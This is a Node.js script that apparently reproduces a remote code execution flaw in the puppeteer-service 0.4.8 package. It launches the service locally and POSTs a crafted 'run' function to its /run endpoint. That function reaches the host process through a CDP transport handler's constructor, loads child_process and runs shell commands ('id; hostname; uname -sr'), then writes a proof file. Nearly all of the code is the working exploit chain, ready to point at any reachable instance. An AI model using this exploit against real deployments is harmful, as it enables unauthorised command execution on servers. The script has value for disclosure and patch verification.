import { spawn } from "node:child_process";
import { existsSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { networkInterfaces, tmpdir } from "node:os";
import { join } from "node:path";

const packageDir = process.env.PUPPETEER_SERVICE_DIR;
const chrome = process.env.CHROME_PATH;
if (!packageDir || !chrome || !existsSync(packageDir) || !existsSync(chrome)) {
  console.error(
    "Set PUPPETEER_SERVICE_DIR to the extracted puppeteer-service@0.4.8 package and CHROME_PATH to Chromium",
  );
  process.exit(1);
}
const hostAddress =
  Object.values(networkInterfaces())
    .flat()
    .find((address) => address && address.family === "IPv4" && !address.internal)?.address ??
  "127.0.0.1";
const lab = mkdtempSync(join(tmpdir(), "puppeteer-service-repro-"));
const proofPath = join(lab, "HOST_RCE_PROOF.txt");
const port = 32192;
const runner = join(lab, "server.js");
writeFileSync(
  runner,
  `const PuppeteerService = require(${JSON.stringify(join(packageDir, "src/index.js"))});
PuppeteerService({
  port: ${port},
  puppeteer: {
    executablePath: ${JSON.stringify(chrome)},
    args: ["--no-sandbox", "--disable-setuid-sandbox", "--disable-dev-shm-usage"]
  }
}).then(() => console.log("READY")).catch((error) => {
  console.error("STARTFAIL", error);
  process.exit(1);
});
`,
);

const server = spawn(process.execPath, [runner], {
  detached: true,
  stdio: ["ignore", "pipe", "pipe"],
});

try {
  await new Promise((resolve, reject) => {
    let output = "";
    const timer = setTimeout(() => reject(new Error(`server did not start: ${output}`)), 20000);
    const onData = (chunk) => {
      output += chunk;
      if (output.includes(`Server started on ${port} port`)) {
        clearTimeout(timer);
        resolve();
      }
    };
    server.stdout.on("data", onData);
    server.stderr.on("data", onData);
    server.on("exit", (code) => reject(new Error(`server exited ${code}: ${output}`)));
  });

  const runSource = `async function(page){
  var AsyncFunction = page._client._connection._transport.onmessage.constructor;
  var hostProcess = await AsyncFunction("return process")();
  var hostChildProcess = hostProcess.getBuiltinModule("child_process");
  var proofPath = ${JSON.stringify(proofPath)};
  var hostOutput = hostChildProcess.execSync(
    "id; hostname; uname -sr; echo PUPPETEER_SERVICE_HOST_RCE_20261218 > " + proofPath
  ).toString();
  return {
    marker: "PUPPETEER_SERVICE_HOST_RCE_20261218",
    nodePid: hostProcess.pid,
    nodeVersion: hostProcess.version,
    hostOutput: hostOutput
  };
}`;
  const response = await fetch(`http://${hostAddress}:${port}/run`, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ data: `({url:"about:blank", run: ${runSource}})` }),
  });
  const body = await response.text();
  console.log(`listener=${hostAddress}:${port} status=${response.status}`);
  console.log(`body=${body}`);
  console.log(`proof=${readFileSync(proofPath, "utf8").trim()}`);
} finally {
  try {
    process.kill(-server.pid, "SIGTERM");
  } catch {}
  rmSync(lab, { recursive: true, force: true });
}
